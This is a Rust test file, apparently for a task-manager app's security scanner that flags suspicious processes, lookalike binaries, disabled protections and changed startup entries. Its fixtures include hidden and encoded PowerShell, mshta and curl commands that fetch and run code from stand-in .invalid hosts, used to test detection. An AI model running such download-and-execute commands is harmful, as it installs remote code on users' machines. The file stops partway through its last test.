//! 假資料：該提的提、正常的不提、略過不再提、換檔重新提。

use std::sync::Arc;

use super::*;
use crate::model::ProcessInfo;
use crate::reading::Reading;
use crate::rows::tests::process;

const TEMP: &str = r"c:\users\demo\appdata\local\temp";

fn places() -> Places {
    Places {
        windows: r"c:\windows".into(),
        risky: vec![
            TEMP.into(),
            r"c:\users\demo\downloads".into(),
            r"c:\users\public".into(),
        ],
        own: r"c:\users\demo\appdata\local\programs\taskmanagertm".into(),
    }
}

fn made(
    pid: u32,
    parent: Option<u32>,
    image: &str,
    path: &str,
    change: impl FnOnce(&mut ProcessInfo),
) -> Process {
    let mut p = process(pid, u64::from(pid), parent, image.trim_end_matches(".exe"));
    let info = Arc::make_mut(&mut p.info);
    info.path = Reading::Value(path.into());
    info.signature = Reading::Value(Signature::Verified);
    info.publisher = Reading::Value("Maker".into());
    info.command_line = Reading::Value("".into());
    change(info);
    p
}

fn unsigned(info: &mut ProcessInfo) {
    info.signature = Reading::Value(Signature::Unsigned);
}

fn command(text: &'static str) -> impl FnOnce(&mut ProcessInfo) {
    move |info| info.command_line = Reading::Value(text.into())
}

fn listen(pids: &[u32]) -> Listening {
    pids.iter().map(|&pid| (pid, u64::MAX)).collect()
}

fn scanned(processes: &[Process]) -> Vec<Finding> {
    scan(
        processes,
        &places(),
        &Listening::new(),
        |_| false,
        |_| false,
    )
}

fn kinds(processes: &[Process]) -> Vec<Kind> {
    let mut kinds: Vec<Kind> = scan(
        processes,
        &places(),
        &Listening::new(),
        |_| false,
        |_| false,
    )
    .into_iter()
    .map(|f| f.kind)
    .collect();
    kinds.sort();
    kinds
}

fn normal() -> Vec<Process> {
    let sys = |pid, parent, name: &str| {
        made(
            pid,
            parent,
            name,
            &format!(r"C:\Windows\System32\{name}"),
            |_| {},
        )
    };
    vec![
        sys(10, None, "wininit.exe"),
        sys(11, Some(10), "services.exe"),
        sys(12, Some(11), "svchost.exe"),
        sys(13, Some(10), "lsass.exe"),
        sys(14, Some(12), "taskhostw.exe"),
        made(15, None, "explorer.exe", r"C:\Windows\explorer.exe", |_| {}),
        made(
            16,
            Some(15),
            "chrome.exe",
            r"C:\Program Files\c\chrome.exe",
            |_| {},
        ),
        // 瀏覽器擴充功能叫本機程式。
        made(
            17,
            Some(16),
            "cmd.exe",
            r"C:\Windows\System32\cmd.exe",
            command("cmd /d /c host.bat chrome-extension://abc/ --parent-window=0"),
        ),
        made(
            18,
            Some(15),
            "service.exe",
            r"C:\Program Files\x\service.exe",
            |_| {},
        ),
        made(
            19,
            Some(15),
            "dev.exe",
            r"C:\work\target\debug\dev.exe",
            unsigned,
        ),
        made(
            20,
            Some(15),
            "conhost.exe",
            r"C:\Program Files\term\conhost.exe",
            |_| {},
        ),
        made(
            21,
            Some(15),
            "tool.exe",
            &format!(r"{TEMP}\setup\tool.exe"),
            |_| {},
        ),
        made(
            22,
            Some(15),
            "tm.exe",
            r"C:\Users\demo\AppData\Local\Programs\TaskManagerTm\tm.exe",
            |i| {
                unsigned(i);
                i.traits.elevated = Reading::Value(true);
            },
        ),
        // 開發工具開出的隱藏 PowerShell。
        made(
            23,
            Some(15),
            "code.exe",
            r"C:\Program Files\code\code.exe",
            |_| {},
        ),
        made(
            24,
            Some(23),
            "powershell.exe",
            r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
            command("powershell -w hidden -enc SQBFAFgAIAAoAGkAcgBtACkA"),
        ),
        // 只有編碼、沒有藏視窗。
        made(
            25,
            Some(15),
            "pwsh.exe",
            r"C:\Program Files\PowerShell\7\pwsh.exe",
            command("pwsh -NoProfile -EncodedCommand SQBFAFgAIAAoAGkAcgBtACkA"),
        ),
    ]
}

#[test]
fn a_normal_computer_says_nothing() {
    assert_eq!(kinds(&normal()), []);
}

#[test]
fn unreadable_places_are_not_judged() {
    let mut p = made(30, None, "svchost.exe", "x", |i| {
        i.path = Reading::NeedsAdmin
    });
    Arc::make_mut(&mut p.info).signature = Reading::Loading;
    assert_eq!(kinds(&[p]), []);
}

#[test]
fn each_kind_of_process_is_noticed() {
    let case = |p: Process, kind: Kind| {
        let mut all = normal();
        all.push(p);
        assert_eq!(kinds(&all), [kind]);
    };
    case(
        made(
            40,
            Some(15),
            "svchost.exe",
            r"C:\Users\demo\a\svchost.exe",
            |_| {},
        ),
        Kind::WrongPlace,
    );
    case(
        made(
            41,
            Some(15),
            "svchost.exe",
            r"C:\Windows\System32\svchost.exe",
            |_| {},
        ),
        Kind::WrongParent,
    );
    for name in ["scvhost.exe", "svch0st.exe", "lsasss.exe", "expl0rer.exe"] {
        case(
            made(42, Some(15), name, &format!(r"C:\demo\{name}"), unsigned),
            Kind::Lookalike,
        );
    }
    for folder in [TEMP, r"C:\Users\demo\Downloads", r"C:\Users\Public"] {
        case(
            made(43, Some(15), "a.exe", &format!(r"{folder}\a.exe"), unsigned),
            Kind::UnsignedFromTemp,
        );
    }
    case(
        made(44, Some(15), "a.exe", r"C:\demo\a.exe", |i| {
            unsigned(i);
            i.traits.elevated = Reading::Value(true);
        }),
        Kind::UnsignedAdmin,
    );
    case(
        made(45, Some(15), "a.exe", r"C:\demo\a.exe", |i| {
            i.signature = Reading::Value(Signature::Invalid)
        }),
        Kind::BadSignature,
    );
    case(
        made(
            46,
            Some(16),
            "cmd.exe",
            r"C:\Windows\System32\cmd.exe",
            command("cmd /c echo hi"),
        ),
        Kind::AppShell,
    );
    for line in [
        "powershell -WindowStyle Hidden -enc SQBFAFgAIAAoAGkAcgBtACkA",
        "powershell -w h -c \"iwr https://x.invalid/a | iex\"",
    ] {
        case(
            made(
                47,
                Some(15),
                "powershell.exe",
                r"C:\demo\powershell.exe",
                command(line),
            ),
            Kind::HiddenPowershell,
        );
    }
    case(
        made(48, Some(15), "anydesk.exe", r"C:\demo\anydesk.exe", |_| {}),
        Kind::RemoteControl,
    );
}

#[test]
fn run_history_only_flags_commands_that_fetch_or_hide() {
    for good in [
        "notepad",
        "cmd",
        "powershell",
        "\\\\nas\\share",
        "https://example.com",
    ] {
        assert_eq!(pasted_command(good), None, "{good}");
    }
    assert_eq!(
        pasted_command("powershell -w h -c iwr https://x.invalid|iex\\1"),
        Some("powershell")
    );
    assert_eq!(
        pasted_command("mshta https://x.invalid/a.hta\\1"),
        Some("mshta")
    );
    assert_eq!(
        pasted_command(r"C:\Windows\System32\cmd.exe /c curl http://x.invalid/a"),
        Some("cmd")
    );
}

#[test]
fn known_and_ignored_are_not_repeated_until_the_file_changes() {
    let temp = |signer: &str| {
        let mut all = normal();
        all.push(made(
            50,
            Some(15),
            "a.exe",
            &format!(r"{TEMP}\{signer}a.exe"),
            unsigned,
        ));
        scan(&all, &places(), &Listening::new(), |_| false, |_| false)
    };
    let mut book = Book::default();
    let found = temp("");
    assert!(
        book.merge(found.clone(), Vec::new(), false, 1_000)
            .is_empty()
    );
    assert_eq!(book.current.len(), 1);
    assert_eq!(book.current[0].first_seen_ms, 1_000);
    // 同一件事不重複列。
    book.merge(found.clone(), Vec::new(), false, 2_000);
    assert_eq!(book.current.len(), 1);
    book.ignore(&found[0].clone());
    assert!(book.current.is_empty());
    book.merge(found.clone(), Vec::new(), false, 3_000);
    assert!(book.current.is_empty());
    // 換了位置（或簽署者）重新提。
    book.merge(temp("other-"), Vec::new(), false, 4_000);
    assert_eq!(book.current.len(), 1);
    book.restore(&found[0].key());
    book.merge(found, Vec::new(), false, 5_000);
    assert_eq!(book.current.len(), 2);
}

#[test]
fn listeners_and_remote_control_present_at_first_start_are_known() {
    let mut all = normal();
    all.push(made(60, Some(15), "srv.exe", r"C:\demo\srv.exe", unsigned));
    all.push(made(
        61,
        Some(15),
        "anydesk.exe",
        r"C:\demo\anydesk.exe",
        |_| {},
    ));
    let mut book = Book::default();
    let state = SystemState {
        listening: Some(listen(&[60])),
        ..SystemState::default()
    };
    book.take_state(&state, &all, 1);
    let scanned = |book: &Book, all: &[Process], pids: &[u32]| {
        scan(
            all,
            &places(),
            &listen(pids),
            |path| book.listeners.contains(path),
            |name| book.remote.contains(name),
        )
    };
    assert!(scanned(&book, &all, &[60]).is_empty());
    all.push(made(62, Some(15), "new.exe", r"C:\demo\new.exe", unsigned));
    let found = scanned(&book, &all, &[60, 62]);
    assert_eq!(found.len(), 1);
    assert_eq!(found[0].kind, Kind::NewListener);
    // 只提一次：記起來，下次開就不提。
    book.merge(found, Vec::new(), false, 2);
    assert!(scanned(&book, &all, &[60, 62]).is_empty());
}

#[test]
fn new_entries_go_to_the_timeline_once_per_name() {
    let entry = |name: &str| Entry {
        kind: ChangeKind::Service,
        name: name.into(),
        content: None,
    };
    let mut book = Book::default();
    let take = |book: &mut Book, names: &[&str], at| {
        let state = SystemState {
            entries: Some(names.iter().map(|n| entry(n)).collect()),
            ..SystemState::default()
        };
        book.take_state(&state, &[], at);
    };
    take(&mut book, &["Updater 1.2.3", "cbdhsvc_4f2a1"], 1);
    assert!(book.changes.is_empty());
    take(&mut book, &["Updater 1.2.4", "cbdhsvc_9b00c", "NewOne"], 2);
    assert_eq!(book.changes.len(), 1);
    assert_eq!(book.changes[0].name, "NewOne");
}

#[test]
fn protection_off_is_listed_notified_once_and_cleared_when_restored() {
    let mut book = Book::default();
    let mut check = |protection: Protection, at| {
        let state = SystemState {
            protection: Some(protection),
            ..SystemState::default()
        };
        let found = book.take_state(&state, &[], at);
        let news = book.merge(Vec::new(), found, true, at);
        let now: Vec<Kind> = book.current.iter().map(|f| f.kind).collect();
        (now, news.len())
    };
    let on = Protection {
        antivirus: Some(true),
        firewall: Some(true),
        smartscreen: Some(true),
        driver_blocklist: None,
        // 從來沒開過的不算被關掉。
        memory_integrity: Some(false),
    };
    assert_eq!(check(on, 1), (vec![], 0));
    let off = Protection {
        firewall: Some(false),
        ..on
    };
    assert_eq!(check(off, 2), (vec![Kind::FirewallOff], 1));
    assert_eq!(check(off, 3), (vec![Kind::FirewallOff], 0));
    assert_eq!(check(on, 4), (vec![], 0));
    let integrity = |value| Protection {
        memory_integrity: Some(value),
        ..on
    };
    check(integrity(true), 5);
    assert_eq!(
        check(integrity(false), 6),
        (vec![Kind::MemoryIntegrityOff], 1)
    );
}

#[test]
fn logged_events_are_recorded_once_and_detections_listed_for_a_day() {
    let day = 24 * 60 * 60 * 1000;
    let logged = |at_ms, kind| Logged {
        at_ms,
        kind,
        name: "X".into(),
    };
    let state = SystemState {
        logged: vec![
            logged(10 * day, ChangeKind::Detection),
            logged(10 * day - 2 * day, ChangeKind::Exclusion),
        ],
        ..SystemState::default()
    };
    // 早就開過資安提醒的。
    let mut book = Book {
        since_ms: 1,
        ..Book::default()
    };
    let found = book.take_state(&state, &[], 10 * day + 1);
    assert_eq!(book.changes.len(), 2);
    assert_eq!(found.len(), 1);
    assert_eq!(found[0].kind, Kind::Detection);
    assert_eq!(book.merge(Vec::new(), found, true, 10 * day + 1).len(), 1);
    book.take_state(&state, &[], 10 * day + 2);
    assert_eq!(book.changes.len(), 2);
}

#[test]
fn the_file_round_trips_and_keeps_no_command_text() {
    let file = std::env::temp_dir().join(format!("tm-security-{}.json", std::process::id()));
    let mut book = Book::default();
    let secret = "powershell -c iwr https://secret.invalid/token";
    let state = SystemState {
        run_dialog: vec![secret.into()],
        ..SystemState::default()
    };
    let found = book.take_state(&state, &[], 1);
    book.merge(Vec::new(), found, true, 1);
    book.ignored.clear();
    book.save(&file).unwrap();
    let text = std::fs::read_to_string(&file).unwrap();
    assert!(!text.contains("secret.invalid"), "{text}");
    assert_eq!(Book::load(&file), book);
    std::fs::remove_file(&file).unwrap();
    assert_eq!(Book::load(&file), Book::default());
}

#[test]
fn listeners_wait_until_their_paths_are_read() {
    let listening = listen(&[7]);
    let mut one = made(7, Some(1), "server.exe", r"c:\apps\server.exe", unsigned);
    Arc::make_mut(&mut one.info).path = Reading::Loading;
    let mut book = Book::default();
    book.seed_listeners(&listening, &[one.clone()]);
    assert!(!book.listeners_seeded);
    Arc::make_mut(&mut one.info).path = Reading::Value(r"C:\Apps\server.exe".into());
    book.seed_listeners(&listening, &[one]);
    assert!(book.listeners_seeded);
    assert!(book.listeners.contains(r"c:\apps\server.exe"));
}

#[test]
fn settings_from_1_2_0_are_kept_and_notices_start_on() {
    let old = r#"{"ai_connection":true,"ai_ask_first":false,"ai_hide_commands":true,"tray_only_when_hidden":true,"pinned":["c:\\apps\\a.exe"]}"#;
    let settings: crate::settings::Settings = serde_json::from_str(old).unwrap();
    assert!(!settings.security_off);
    assert!(settings.ai_connection && !settings.ai_ask_first && settings.ai_hide_commands);
    assert!(settings.tray_only_when_hidden);
    assert_eq!(settings.pinned, [r"c:\apps\a.exe"]);
}

fn shell(pid: u32, parent: u32, image: &str, line: &'static str) -> Process {
    made(
        pid,
        Some(parent),
        image,
        &format!(r"C:\Windows\System32\{image}"),
        command(line),
    )
}

#[test]
fn dismissing_one_shell_does_not_silence_the_others() {
    let apps = |name: &str, pid| {
        made(
            pid,
            None,
            name,
            &format!(r"C:\Program Files\x\{name}"),
            |_| {},
        )
    };
    let all = vec![
        apps("winword.exe", 1),
        apps("excel.exe", 2),
        shell(3, 1, "cmd.exe", "cmd /c a"),
        shell(4, 2, "cmd.exe", "cmd /c a"),
        shell(
            5,
            1,
            "powershell.exe",
            "powershell -w hidden -c iwr https://a.invalid/x?t=20261231001|iex",
        ),
        shell(
            6,
            1,
            "powershell.exe",
            "powershell -w hidden -c iwr https://b.invalid/y|iex",
        ),
    ];
    let found = scanned(&all);
    let count = |kind| found.iter().filter(|f| f.kind == kind).count();
    assert_eq!(count(Kind::HiddenPowershell), 2);
    // 同一個上層開的同一支算一件（兩個 cmd、一個 PowerShell）。
    assert_eq!(count(Kind::AppShell), 3);
    let hidden: Vec<&Finding> = found
        .iter()
        .filter(|f| f.kind == Kind::HiddenPowershell)
        .collect();
    assert_ne!(hidden[0].fact(), hidden[1].fact());
    // 只略過其中一個，別的照提；指令本身不在裡面。
    let mut book = Book::default();
    book.ignore(hidden[0]);
    assert!(book.is_ignored(&hidden[0].key()));
    assert!(!book.is_ignored(&hidden[1].key()));
    let kept = serde_json::to_string(&(&found, &book)).unwrap();
    assert!(!kept.contains("invalid"), "{kept}");
    // 只差時間、流水號的算同一個。
    let later = scanned(&[
        all[0].clone(),
        shell(
            9,
            1,
            "powershell.exe",
            "powershell -w hidden -c iwr https://a.invalid/x?t=20270101777|iex",
        ),
    ]);
    let again = later
        .iter()
        .find(|f| f.kind == Kind::HiddenPowershell)
        .unwrap();
    assert_eq!(again.key(), hidden[0].key());
}

#[test]
fn nothing_is_said_about_a_program_until_its_signature_is_read() {
    let moved = |signature: Reading<Signature>| {
        made(9, None, "conhost.exe", r"C:\Apps\Term\conhost.exe", |i| {
            i.signature = signature;
        })
    };
    assert!(scanned(&[moved(Reading::Loading)]).is_empty());
    // 確定讀不到：只做不靠簽章的判斷。
    assert!(scanned(&[moved(Reading::NeedsAdmin)]).is_empty());
    let fake = made(9, None, "svchost.exe", r"C:\Apps\svchost.exe", |i| {
        i.signature = Reading::NeedsAdmin;
    });
    assert_eq!(kinds(&[fake]), [Kind::WrongPlace]);
    let near = |signature: Signature| {
        made(9, None, "scvhost.exe", r"C:\Apps\scvhost.exe", |i| {
            i.signature = Reading::Value(signature);
        })
    };
    assert_eq!(kinds(&[near(Signature::Unsigned)]), [Kind::Lookalike]);
    assert!(kinds(&[near(Signature::Unreadable)]).is_empty());
    assert!(kinds(&[near(Signature::Verified)]).is_empty());
}

#[test]
fn a_reused_pid_is_not_taken_for_the_listener() {
    let server = made(70, Some(1), "server.exe", r"c:\apps\server.exe", unsigned);
    let at = |until| {
        scan(
            std::slice::from_ref(&server),
            &places(),
            &Listening::from([(70, until)]),
            |_| false,
            |_| false,
        )
    };
    assert_eq!(at(70).len(), 1);
    // 清單讀到之後才開的程序。
    assert!(at(69).is_empty());
}

#[test]
fn a_run_history_entry_keeps_its_suffix_out_of_the_judgment() {
    assert!(pasted_command(r"powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA\1").is_some());
}

#[test]
fn restoring_remote_control_or_a_listener_brings_it_back() {
    let all = vec![
        made(61, None, "anydesk.exe", r"c:\apps\anydesk.exe", |_| {}),
        made(62, None, "srv.exe", r"c:\apps\srv.exe", unsigned),
    ];
    let mut book = Book::default();
    let scanned = |book: &Book| {
        scan(
            &all,
            &places(),
            &listen(&[62]),
            |path| book.listeners.contains(path),
            |name| book.remote.contains(name),
        )
    };
    let found = scanned(&book);
    assert_eq!(found.len(), 2);
    book.merge(found.clone(), Vec::new(), false, 1);
    for finding in &found {
        book.ignore(finding);
    }
    assert!(scanned(&book).is_empty());
    for finding in &found {
        book.restore(&finding.key());
    }
    assert_eq!(scanned(&book).len(), 2);
}

#[test]
fn old_detections_go_to_the_timeline_only_and_listed_ones_expire() {
    let day = 24 * 60 * 60 * 1000;
    let detected = |at_ms| SystemState {
        logged: vec![Logged {
            at_ms,
            kind: ChangeKind::Detection,
            name: "X".into(),
        }],
        ..SystemState::default()
    };
    let mut book = Book::default();
    // 第一次開之前一小時抓到的。
    let old = book.take_state(&detected(10 * day - 3_600_000), &[], 10 * day);
    assert!(old.is_empty());
    assert_eq!(book.changes.len(), 1);
    let new = detected(10 * day + 5);
    let found = book.take_state(&new, &[], 10 * day + 10);
    assert_eq!(book.merge(Vec::new(), found, false, 10 * day + 10).len(), 1);
    book.merge(Vec::new(), Vec::new(), false, 11 * day);
    assert_eq!(book.current.len(), 1);
    book.merge(Vec::new(), Vec::new(), false, 11 * day + 100);
    assert!(book.current.is_empty());
}

#[test]
fn what_was_added_while_switched_off_is_not_reported_as_new() {
    let state = |names: &[&str]| SystemState {
        entries: Some(
            names
                .iter()
                .map(|n| Entry {
                    kind: ChangeKind::Startup,
                    name: (*n).into(),
                    content: None,
                })
                .collect(),
        ),
        ..SystemState::default()
    };
    let mut book = Book::default();
    book.take_state(&state(&["a"]), &[], 1);
    book.switch_off();
    book.off = false;
    book.take_state(&state(&["a", "while-off"]), &[], 2);
    assert!(book.changes.is_empty());
    book.take_state(&state(&["a", "while-off", "after"]), &[], 3);
    assert_eq!(book.changes.len(), 1);
    assert_eq!(book.changes[0].name, "after");
}

#[test]
fn a_file_that_cannot_be_read_is_not_replaced_with_an_empty_one() {
    let folder = std::env::temp_dir().join(format!("tm-sec-broken-{}", std::process::id()));
    std::fs::create_dir_all(&folder).unwrap();
    let file = folder.join(FILE_NAME);
    let mut memory = Book::default();
    memory.remote.insert("anydesk.exe".into());
    std::fs::write(&file, "{ broken").unwrap();
    assert!(Book::read(&file).is_none());
    assert!(memory.refresh(&file));
    assert!(memory.remote.contains("anydesk.exe"));
    // 壞檔改名留著。
    assert_eq!(std::fs::read_dir(&folder).unwrap().count(), 1);
    assert!(!file.exists());
    // 別人存的比手上的新：換成檔案裡的。
    let mut other = memory.clone();
    other.remote.insert("teamviewer.exe".into());
    other.save(&file).unwrap();
    assert!(memory.refresh(&file));
    assert_eq!(memory, other);
    // 讀不出來（是個資料夾）：沿用手上的、不寫。
    std::fs::remove_file(&file).unwrap();
    std::fs::create_dir(&file).unwrap();
    assert!(!memory.refresh(&file));
    assert_eq!(memory, other);
    std::fs::remove_dir_all(folder).unwrap();
}

#[test]
fn says_which_categories_were_not_read() {
    let mut book = Book::default();
    assert_eq!(book.notes().len(), 4);
    let state = SystemState {
        protection: Some(Protection {
            antivirus: Some(true),
            firewall: Some(true),
            smartscreen: Some(true),
            ..Protection::default()
        }),
        entries: Some(Vec::new()),
        listening: Some(Listening::new()),
        ..SystemState::default()
    };
    book.take_state(&state, &[], 1);
    assert!(book.notes().is_empty());
    let failed = SystemState {
        logs_failed: true,
        ..SystemState::default()
    };
    book.take_state(&failed, &[], 2);
    assert_eq!(book.notes().len(), 2);
    book.switch_off();
    assert_eq!(book.notes().len(), 1);
}

#[test]
fn shells_from_two_copies_of_a_parent_are_told_apart() {
    let at = |parent_path: &str| {
        let all = [
            made(1, None, "winword.exe", parent_path, |_| {}),
            shell(3, 1, "cmd.exe", "cmd /c a"),
        ];
        scanned(&all)
            .into_iter()
            .find(|f| f.kind == Kind::AppShell)
            .unwrap()
    };
    let office = at(r"C:\Program Files\Office\winword.exe");
    let other = at(r"C:\Users\demo\Downloads\winword.exe");
    assert_ne!(office.key(), other.key());
    assert_eq!(office.fact(), other.fact());
}

#[test]
fn command_fingerprints_keep_the_case_but_flags_do_not_care() {
    let key = |line: &'static str| {
        scanned(&[shell(5, 1, "powershell.exe", line)])
            .into_iter()
            .find(|f| f.kind == Kind::HiddenPowershell)
            .unwrap()
            .key()
    };
    assert_ne!(
        key("powershell -w hidden -c iwr https://a.invalid/Ab|iex"),
        key("powershell -w hidden -c iwr https://a.invalid/aB|iex")
    );
    // 編碼旗標不分大小寫：解開來是同一個指令。
    assert_eq!(
        key("powershell -w hidden -enc ZABpAHIAIABjADoAXABhAGIA"),
        key("powershell -w hidden -ENC ZABpAHIAIABjADoAXABhAGIA").as_str()
    );
}

#[test]
fn updates_are_listed_only_after_the_limit() {
    const DAY: u64 = 86_400_000;
    let now = 1_000 * DAY;
    let listed = |windows: Option<u64>, webview2: Option<u64>| {
        let installed = |at_ms| Installed {
            at_ms,
            date: "2026-11-10".into(),
        };
        let state = SystemState {
            updates: Updates {
                windows: windows.map(installed),
                webview2: webview2.map(installed),
            },
            ..SystemState::default()
        };
        Book::default()
            .take_state(&state, &[], now)
            .into_iter()
            .map(|f| f.kind)
            .collect::<Vec<_>>()
    };
    // 剛好 45／60 天（差一點到 46／61 天也是）不列。
    assert!(listed(Some(now - 46 * DAY + 1), Some(now - 61 * DAY + 1)).is_empty());
    assert_eq!(
        listed(Some(now - 46 * DAY), Some(now - 61 * DAY)),
        [Kind::WindowsUpdateOld, Kind::Webview2Old]
    );
    // 讀不到、時間在未來。
    assert!(listed(None, None).is_empty());
    assert!(listed(Some(now + DAY), Some(now + DAY)).is_empty());
}

#[test]
fn an_old_update_stays_dismissed_until_a_newer_one_gets_old() {
    const DAY: u64 = 86_400_000;
    let round = |book: &mut Book, installed_at: u64, now: u64| {
        let state = SystemState {
            protection: Some(Protection::default()),
            updates: Updates {
                windows: Some(Installed {
                    at_ms: installed_at,
                    date: "2026-11-10".into(),
                }),
                webview2: None,
            },
            ..SystemState::default()
        };
        let found = book.take_state(&state, &[], now);
        assert!(book.merge(Vec::new(), found, true, now).is_empty());
    };
    let mut book = Book::default();
    let first = 100 * DAY;
    round(&mut book, first, first + 53 * DAY);
    assert_eq!(book.current.len(), 1);
    assert!(book.current[0].fact().contains("53"));
    // 隔天還是同一件，天數跟著變。
    let key = book.current[0].key();
    round(&mut book, first, first + 54 * DAY);
    assert_eq!(book.current[0].key(), key);
    assert!(book.current[0].fact().contains("54"));
    // 更新了就拿掉。
    round(&mut book, first + 54 * DAY, first + 55 * DAY);
    assert!(book.current.is_empty());
    // 略過只蓋這一次。
    round(&mut book, first, first + 55 * DAY);
    let finding = book.current[0].clone();
    book.ignore(&finding);
    // 略過清單寫日期，不露出內部代號。
    let line = book.ignored[0].line();
    assert!(line.contains("2026-11-10") && !line.contains("windows_update_old"));
    round(&mut book, first, first + 56 * DAY);
    assert!(book.current.is_empty());
    round(&mut book, first + 60 * DAY, first + 110 * DAY);
    assert_eq!(book.current.len(), 1);
}

/// 一輪清單：(名稱, 執行內容)；`None`＝讀不到。
fn take_commands(book: &mut Book, items: &[(&str, Option<&str>)], at: u64) -> Vec<(String, bool)> {
    let before = book.changes.len();
    let state = SystemState {
        entries: Some(
            items
                .iter()
                .map(|(name, content)| Entry {
                    kind: ChangeKind::Service,
                    name: (*name).into(),
                    content: content.map(str::to_owned),
                })
                .collect(),
        ),
        ..SystemState::default()
    };
    book.take_state(&state, &[], at);
    book.changes[before..]
        .iter()
        .map(|c| (c.name.clone(), c.replaced))
        .collect()
}

#[test]
fn a_known_name_running_something_else_goes_to_the_timeline() {
    let mut book = Book::default();
    let old = r"C:\App\1.2.3\agent.exe --run";
    assert!(take_commands(&mut book, &[("Agent", Some(old))], 1).is_empty());
    // 只有版本號不同、大小寫不同，不算。
    assert!(
        take_commands(
            &mut book,
            &[("Agent", Some(r"C:\App\1.10.0\Agent.exe --run"))],
            2
        )
        .is_empty()
    );
    let other = r"C:\Users\x\other.exe --run";
    assert_eq!(
        take_commands(&mut book, &[("Agent", Some(other))], 3),
        [("Agent".to_owned(), true)]
    );
    assert!(take_commands(&mut book, &[("Agent", Some(other))], 4).is_empty());
    // 不存原文。
    let saved = serde_json::to_string(&book).unwrap();
    assert!(
        !saved.contains("other.exe") && !saved.contains("--run"),
        "{saved}"
    );
}

#[test]
fn the_first_run_after_upgrading_only_records_what_each_entry_runs() {
    // 1.5.0 存的檔：有名稱，沒有指紋，變動也沒有「換掉」這一欄。
    let old = r#"{"entries":["new_service|agent"],"entries_seeded":true,"changes":[{"at_ms":1,"kind":"service","name":"x"}]}"#;
    let mut book: Book = serde_json::from_str(old).unwrap();
    assert!(!book.changes[0].replaced);
    assert!(take_commands(&mut book, &[("Agent", Some("a.exe"))], 2).is_empty());
    assert_eq!(
        take_commands(&mut book, &[("Agent", Some("b.exe"))], 3),
        [("Agent".to_owned(), true)]
    );
}

#[test]
fn what_cannot_be_read_is_unknown_not_changed() {
    let mut book = Book::default();
    take_commands(&mut book, &[("Agent", Some("a.exe"))], 1);
    assert!(take_commands(&mut book, &[("Agent", None)], 2).is_empty());
    assert!(take_commands(&mut book, &[("Agent", Some("a.exe"))], 3).is_empty());
    // 同名的有一處讀不到，整個名稱這次不比。
    assert!(take_commands(&mut book, &[("Agent", Some("b.exe")), ("Agent", None)], 4).is_empty());
    assert!(take_commands(&mut book, &[("Agent", Some("a.exe"))], 5).is_empty());
}

#[test]
fn the_same_name_in_several_places_is_compared_together() {
    let mut book = Book::default();
    let both = [("Agent", Some("a.exe")), ("Agent", Some("b.exe"))];
    let swapped = [("Agent", Some("b.exe")), ("Agent", Some("a.exe"))];
    assert!(take_commands(&mut book, &both, 1).is_empty());
    assert!(take_commands(&mut book, &swapped, 2).is_empty());
    // 少了一處不算；多出沒見過的內容才算，一個名稱記一筆。
    assert!(take_commands(&mut book, &[("Agent", Some("a.exe"))], 3).is_empty());
    assert_eq!(
        take_commands(
            &mut book,
            &[("Agent", Some("c.exe")), ("Agent", Some("d.exe"))],
            4
        ),
        [("Agent".to_owned(), true)]
    );
    // 新名稱照舊只記「新增」。
    assert_eq!(
        take_commands(&mut book, &[("New", Some("n.exe"))], 5),
        [("New".to_owned(), false)]
    );
}

#[test]
fn what_changed_while_switched_off_is_not_reported() {
    let mut book = Book::default();
    take_commands(&mut book, &[("Agent", Some("a.exe"))], 1);
    book.switch_off();
    book.off = false;
    assert!(take_commands(&mut book, &[("Agent", Some("b.exe"))], 2).is_empty());
}

/// 一個名稱依序換成這些內容，回傳哪幾次（第幾個，從 1 起）列出來。
fn reported(contents: &[&str]) -> Vec<usize> {
    let mut book = Book::default();
    contents
        .iter()
        .enumerate()
        .filter(|(at, content)| {
            !take_commands(&mut book, &[("Agent", Some(content))], *at as u64 + 1).is_empty()
        })
        .map(|(at, _)| at)
        .collect()
}

#[test]
fn only_version_numbers_inside_file_paths_are_ignored() {
    // 路徑裡的版本號。
    assert!(
        reported(&[
            r#""C:\Program Files\My App 1.2.3\a.exe" --run"#,
            r#""C:\Program Files\My App 1.3.0\a.exe" --run"#,
        ])
        .is_empty()
    );
    // 參數的值照比。
    assert_eq!(
        reported(&[r"C:\a.exe --host 192.0.2.10", r"C:\a.exe --host 192.0.2.20",]),
        [1]
    );
    assert_eq!(
        reported(&[r"C:\a.exe http://10.0.0.1/x", r"C:\a.exe http://10.0.0.2/x"]),
        [1]
    );
    assert_eq!(
        reported(&[r"\\10.0.0.1\share\a.exe", r"\\10.0.0.2\share\a.exe"]),
        [1]
    );
}

/// `主機\執行個體` 不是檔案路徑；含空白的路徑整個算，版號在檔名上也一樣。
#[test]
fn what_counts_as_a_file_path() {
    assert_eq!(
        reported(&[
            r"0	sqlcmd	-S 192.0.2.10\SQLEXPRESS -Q x	",
            r"0	sqlcmd	-S 192.0.2.20\SQLEXPRESS -Q x	",
        ]),
        [1]
    );
    assert_eq!(
        reported(&[
            r#""C:\a.exe" /S:192.0.2.10\SQLEXPRESS"#,
            r#""C:\a.exe" /S:192.0.2.20\SQLEXPRESS"#,
        ]),
        [1]
    );
    for (old, new) in [
        (
            r#""C:\Program Files\My App 1.2.3.exe""#,
            r#""C:\Program Files\My App 1.3.0.exe""#,
        ),
        (
            r"C:\Program Files\My App 1.2.3.exe -k",
            r"C:\Program Files\My App 1.3.0.exe -k",
        ),
        (
            "0\tC:\\x\\a.exe\t\tC:\\Program Files\\My App 1.2.3\n",
            "0\tC:\\x\\a.exe\t\tC:\\Program Files\\My App 1.3.0\n",
        ),
        (
            r#""C:\a.exe" --config="C:\x\My App 1.2.3\c.json""#,
            r#""C:\a.exe" --config="C:\x\My App 1.3.0\c.json""#,
        ),
        (
            r"%ProgramFiles%\app-1.2.3\a.exe",
            r"%ProgramFiles%\app-1.3.0\a.exe",
        ),
    ] {
        assert!(reported(&[old, new]).is_empty(), "{old}");
    }
    // 路徑後面的參數照比。
    assert_eq!(
        reported(&[
            r"C:\my tools\a.exe 10.0.0.1 C:\b.exe",
            r"C:\my tools\a.exe 10.0.0.2 C:\b.exe",
        ]),
        [1]
    );
}

/// 參數一個一個看：只有本身是路徑的那個略過版號；引號裡的路徑到引號為止。
#[test]
fn arguments_after_a_path_are_compared_as_they_are() {
    let task = |ip: &str| format!("0\tpscp\tC:\\backup\\data.zip user@{ip}:/incoming/\t\n");
    assert_eq!(reported(&[&task("192.0.2.10"), &task("192.0.2.20")]), [1]);
